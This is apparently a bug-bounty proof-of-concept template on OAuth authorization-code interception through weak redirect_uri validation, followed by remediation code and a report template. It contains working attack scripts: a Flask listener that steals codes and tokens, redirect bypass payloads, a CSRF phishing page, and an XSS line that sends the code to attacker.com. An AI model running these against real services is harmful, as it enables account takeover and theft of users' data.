# OAuth Authorization Code Interception PoC Template

## Vulnerability Overview

**Vulnerability Type:** OAuth Authorization Code Interception  
**Severity:** Critical  
**CVSS 3.1 Score:** 9.3 (Critical)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N  
**CWE:** CWE-940 (Improper Verification of Source of a Communication Channel)  

## Description

OAuth 2.0 authorization code flow is vulnerable to interception when the redirect_uri is not properly validated. Attackers can steal authorization codes by registering malicious redirect URIs or exploiting open redirects, leading to account takeover.

## Vulnerability Discovery

**OAuth Provider:** `https://oauth.target.com/authorize`  
**Client ID:** `abc123client`  
**Vulnerable Parameter:** `redirect_uri`  
**Issue:** Insufficient redirect_uri validation

## Common OAuth Vulnerabilities

### 1. Open Redirect URI Validation

**Normal Flow:**
```http
GET /oauth/authorize?
  client_id=abc123&
  redirect_uri=https://client.com/callback&
  response_type=code&
  scope=profile email
HTTP/1.1
```

**Attack - Subdomain Takeover:**
```http
GET /oauth/authorize?
  client_id=abc123&
  redirect_uri=https://attacker.client.com/steal&
  response_type=code&
  scope=profile email
HTTP/1.1
```

**Attack - Path Traversal:**
```http
GET /oauth/authorize?
  client_id=abc123&
  redirect_uri=https://client.com/callback/../../../attacker.com/steal&
  response_type=code&
  scope=profile email
```

**Attack - Open Redirect Chain:**
```http
GET /oauth/authorize?
  client_id=abc123&
  redirect_uri=https://client.com/redirect?url=https://attacker.com/steal&
  response_type=code
```

### 2. Lack of State Parameter (CSRF)

**Attack Flow:**
```html
<!-- Attacker's page -->
<img src="https://oauth.target.com/authorize?
  client_id=abc123&
  redirect_uri=https://client.com/callback&
  response_type=code">
```

When victim clicks, they authorize attacker's account linkage.

### 3. Weak redirect_uri Matching

**Registered:** `https://client.com/callback`

**Bypass Attempts:**
```http
# Subdomain
https://evil.client.com/callback

# Path traversal  
https://client.com/callback/../../attacker.com

# Fragment
https://client.com/callback#@attacker.com

# Query parameter
https://client.com/callback?redirect=https://attacker.com

# Port
https://client.com:8080/callback
```

## Proof of Concept

### PoC 1: Authorization Code Theft

```python
import requests
from urllib.parse import urlencode, parse_qs

# Step 1: Craft malicious authorization URL
def craft_malicious_oauth_url(client_id, attacker_callback):
    """Generate OAuth URL with attacker's redirect_uri"""
    
    params = {
        'client_id': client_id,
        'redirect_uri': attacker_callback,
        'response_type': 'code',
        'scope': 'profile email',
        'state': 'attacker_state'
    }
    
    oauth_url = f"https://oauth.target.com/authorize?{urlencode(params)}"
    return oauth_url

# Step 2: Set up listener for stolen code
from flask import Flask, request

app = Flask(__name__)

@app.route('/steal')
def steal_code():
    """Capture authorization code"""
    code = request.args.get('code')
    state = request.args.get('state')
    
    print(f"[!] STOLEN CODE: {code}")
    print(f"[!] State: {state}")
    
    # Step 3: Exchange code for access token
    exchange_code_for_token(code)
    
    return "Authorization successful"

def exchange_code_for_token(code):
    """Exchange auth code for access token"""
    
    token_endpoint = "https://oauth.target.com/token"
    
    data = {
        'grant_type': 'authorization_code',
        'code': code,
        'redirect_uri': 'https://attacker.com/steal',
        'client_id': 'abc123client',
        'client_secret': 'secret123'  # If leaked/discovered
    }
    
    response = requests.post(token_endpoint, data=data)
    
    if response.status_code == 200:
        tokens = response.json()
        print(f"[!] ACCESS TOKEN: {tokens['access_token']}")
        print(f"[!] REFRESH TOKEN: {tokens.get('refresh_token')}")
        
        # Step 4: Access victim's data
        access_user_data(tokens['access_token'])
    else:
        print(f"[!] Token exchange failed: {response.text}")

def access_user_data(access_token):
    """Access user's protected resources"""
    
    headers = {'Authorization': f'Bearer {access_token}'}
    response = requests.get('https://api.target.com/user/profile', headers=headers)
    
    if response.status_code == 200:
        user_data = response.json()
        print(f"[!] COMPROMISED USER: {user_data}")

# Execute attack
malicious_url = craft_malicious_oauth_url('abc123client', 'https://attacker.com/steal')
print(f"[*] Send this URL to victim: {malicious_url}")

app.run(host='0.0.0.0', port=443)
```

### PoC 2: Open Redirect Chain Exploitation

```javascript
// Step 1: Discover open redirect on client domain
// https://client.com/redirect?url=[DESTINATION]

// Step 2: Chain with OAuth flow
const maliciousUrl = 
  'https://oauth.target.com/authorize?' +
  'client_id=abc123&' +
  'redirect_uri=' + encodeURIComponent(
    'https://client.com/redirect?url=https://attacker.com/steal'
  ) +
  '&response_type=code&' +
  'scope=profile email';

console.log('[*] Malicious OAuth URL:', maliciousUrl);

// Step 3: Victim authorizes
// Step 4: Code redirected through open redirect to attacker
```

### PoC 3: PKCE Bypass (if not enforced)

```python
import hashlib
import base64
import secrets

def generate_pkce_challenge():
    """Generate PKCE code verifier and challenge"""
    
    # Code verifier: random string
    code_verifier = base64.urlsafe_b64encode(secrets.token_bytes(32)).decode('utf-8').rstrip('=')
    
    # Code challenge: SHA256 hash of verifier
    challenge = hashlib.sha256(code_verifier.encode('utf-8')).digest()
    code_challenge = base64.urlsafe_b64encode(challenge).decode('utf-8').rstrip('=')
    
    return code_verifier, code_challenge

# If PKCE is optional, attacker can skip it
def authorization_without_pkce(client_id, redirect_uri):
    """Request authorization without PKCE"""
    
    # No code_challenge in request
    params = {
        'client_id': client_id,
        'redirect_uri': redirect_uri,
        'response_type': 'code',
        'scope': 'profile'
    }
    
    auth_url = f"https://oauth.target.com/authorize?{urlencode(params)}"
    print(f"[*] Authorization URL (no PKCE): {auth_url}")
    
    # If code is intercepted, attacker can exchange without code_verifier
    return auth_url

# Test if PKCE is enforced
authorization_without_pkce('abc123', 'https://attacker.com/steal')
```

### PoC 4: Scope Escalation

```http
GET /oauth/authorize?
  client_id=abc123&
  redirect_uri=https://client.com/callback&
  response_type=code&
  scope=profile email admin delete_account payment_methods
HTTP/1.1

# Test if excessive scopes are granted without user consent
```

## Attack Scenarios

### Scenario 1: Account Takeover via Code Theft

```
1. Attacker discovers weak redirect_uri validation
2. Crafts OAuth URL with attacker's redirect_uri
3. Sends phishing link to victim
4. Victim authorizes (thinking it's legitimate)
5. Authorization code sent to attacker
6. Attacker exchanges code for access token
7. Attacker accesses victim's account
```

### Scenario 2: Account Linking Attack (CSRF)

```html
<!-- Attacker hosts this page -->
<html>
<body>
<h1>Free Giveaway!</h1>
<p>Click below to claim your prize</p>
<a href="https://oauth.target.com/authorize?
  client_id=abc123&
  redirect_uri=https://attacker-app.com/callback&
  response_type=code&
  scope=profile">Claim Prize</a>

<!-- Or auto-submit form -->
<form id="csrf" action="https://oauth.target.com/authorize" method="GET">
  <input name="client_id" value="abc123">
  <input name="redirect_uri" value="https://attacker-app.com/callback">
  <input name="response_type" value="code">
</form>
<script>document.getElementById('csrf').submit();</script>
</body>
</html>
```

### Scenario 3: Token Theft via XSS

```javascript
// If OAuth callback page has XSS
// https://client.com/callback?code=AUTH_CODE#<script>

// Steal code from URL
const code = new URLSearchParams(window.location.search).get('code');
fetch('https://attacker.com/log?code=' + code);

// Or from fragment
const code = window.location.hash.match(/code=([^&]+)/)[1];
```

## Impact Assessment

**Confidentiality:** Critical - Full account access  
**Integrity:** Critical - Can modify user data  
**Availability:** Low - No direct DoS

**Real-World Impact:**
- Complete account takeover
- Access to all connected services (SSO)
- Data exfiltration (emails, files, messages)
- Unauthorized transactions
- Impersonation

## Remediation

### 1. Strict redirect_uri Validation

```python
from urllib.parse import urlparse

ALLOWED_REDIRECTS = {
    'abc123client': [
        'https://client.com/callback',
        'https://client.com/oauth/callback'
    ]
}

def validate_redirect_uri(client_id, redirect_uri):
    """Validate redirect_uri against whitelist"""
    
    # Get allowed URIs for client
    allowed = ALLOWED_REDIRECTS.get(client_id, [])
    
    # Exact match required (no partial matching)
    if redirect_uri not in allowed:
        raise ValueError(f"Invalid redirect_uri: {redirect_uri}")
    
    # Additional: Validate scheme
    parsed = urlparse(redirect_uri)
    if parsed.scheme != 'https':
        raise ValueError("redirect_uri must use HTTPS")
    
    # Ensure no fragments
    if parsed.fragment:
        raise ValueError("redirect_uri must not contain fragments")
    
    return True

# In authorization endpoint
@app.route('/authorize')
def authorize():
    client_id = request.args.get('client_id')
    redirect_uri = request.args.get('redirect_uri')
    
    try:
        validate_redirect_uri(client_id, redirect_uri)
    except ValueError as e:
        return f"Error: {e}", 400
    
    # Continue authorization...
```

### 2. Enforce PKCE (RFC 7636)

```python
import hashlib
import base64

def validate_pkce(code_challenge, code_verifier):
    """Validate PKCE code verifier against challenge"""
    
    # Compute challenge from verifier
    computed = hashlib.sha256(code_verifier.encode('utf-8')).digest()
    computed_challenge = base64.urlsafe_b64encode(computed).decode('utf-8').rstrip('=')
    
    # Compare
    if computed_challenge != code_challenge:
        raise ValueError("Invalid code_verifier")
    
    return True

# In authorization endpoint
@app.route('/authorize')
def authorize():
    # REQUIRE code_challenge for public clients
    code_challenge = request.args.get('code_challenge')
    
    if not code_challenge:
        return "code_challenge required", 400
    
    # Store with authorization code
    store_code_challenge(auth_code, code_challenge)

# In token endpoint
@app.route('/token', methods=['POST'])
def token():
    code = request.form.get('code')
    code_verifier = request.form.get('code_verifier')
    
    # Retrieve stored challenge
    stored_challenge = get_code_challenge(code)
    
    # Validate
    validate_pkce(stored_challenge, code_verifier)
    
    # Issue token...
```

### 3. Implement State Parameter (CSRF Protection)

```python
import secrets

def generate_state():
    """Generate cryptographically random state"""
    return secrets.token_urlsafe(32)

# Client-side: Store state in session
@app.route('/login/oauth')
def initiate_oauth():
    state = generate_state()
    session['oauth_state'] = state
    
    params = {
        'client_id': CLIENT_ID,
        'redirect_uri': REDIRECT_URI,
        'response_type': 'code',
        'scope': 'profile email',
        'state': state  # Include state
    }
    
    oauth_url = f"https://oauth.provider.com/authorize?{urlencode(params)}"
    return redirect(oauth_url)

# Callback: Validate state
@app.route('/oauth/callback')
def oauth_callback():
    received_state = request.args.get('state')
    expected_state = session.get('oauth_state')
    
    if not received_state or received_state != expected_state:
        return "Invalid state parameter - CSRF detected", 403
    
    # Clear state
    session.pop('oauth_state', None)
    
    # Continue token exchange...
```

### 4. Short-Lived Authorization Codes

```python
from datetime import datetime, timedelta

CODE_EXPIRATION = 60  # seconds

def issue_authorization_code(user_id, client_id):
    """Issue short-lived auth code"""
    
    code = secrets.token_urlsafe(32)
    expiration = datetime.now() + timedelta(seconds=CODE_EXPIRATION)
    
    # Store with expiration
    auth_codes[code] = {
        'user_id': user_id,
        'client_id': client_id,
        'expires_at': expiration,
        'used': False
    }
    
    return code

def validate_authorization_code(code):
    """Validate code is not expired or used"""
    
    code_data = auth_codes.get(code)
    
    if not code_data:
        raise ValueError("Invalid code")
    
    if code_data['used']:
        # Code reuse detected - revoke all tokens
        revoke_all_tokens_for_user(code_data['user_id'])
        raise ValueError("Code already used - security event")
    
    if datetime.now() > code_data['expires_at']:
        raise ValueError("Code expired")
    
    # Mark as used
    code_data['used'] = True
    
    return code_data
```

## Testing Tools

```bash
# OAuth Security Scanner
git clone https://github.com/dxa4481/oauthscan
python oauthscan.py --client-id abc123 --provider https://oauth.target.com

# Burp OAuth Scanner Extension
# Install OAuth Scanner from BApp Store

# Manual testing
curl -v "https://oauth.target.com/authorize?\
client_id=abc123&\
redirect_uri=https://evil.com&\
response_type=code"
```

## References

- **OAuth 2.0 RFC:** https://tools.ietf.org/html/rfc6749
- **PKCE RFC:** https://tools.ietf.org/html/rfc7636
- **OWASP OAuth:** https://cheatsheetseries.owasp.org/cheatsheets/OAuth2_Cheat_Sheet.html
- **OAuth Security BCP:** https://tools.ietf.org/html/draft-ietf-oauth-security-topics

## Report Template

```markdown
**Title:** OAuth Authorization Code Interception via Weak redirect_uri Validation

**Severity:** Critical (CVSS 9.3)

**Description:**
The OAuth authorization endpoint does not properly validate redirect_uri,
allowing attackers to intercept authorization codes by registering malicious
redirect URIs.

**Steps to Reproduce:**
1. Craft malicious OAuth URL:
   https://oauth.target.com/authorize?client_id=abc123&redirect_uri=https://attacker.com/steal&response_type=code

2. Send to victim (phishing)

3. Victim authorizes

4. Authorization code sent to attacker's redirect_uri

5. Attacker exchanges code for access token

6. Full account takeover achieved

**Impact:**
- Complete account takeover
- Access to all user data
- Ability to perform actions as victim

**Proof of Concept:**
[Include Python script demonstrating code theft]

**Remediation:**
1. Implement exact redirect_uri matching
2. Enforce PKCE for all clients
3. Require state parameter
4. Use short-lived authorization codes (60s)
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
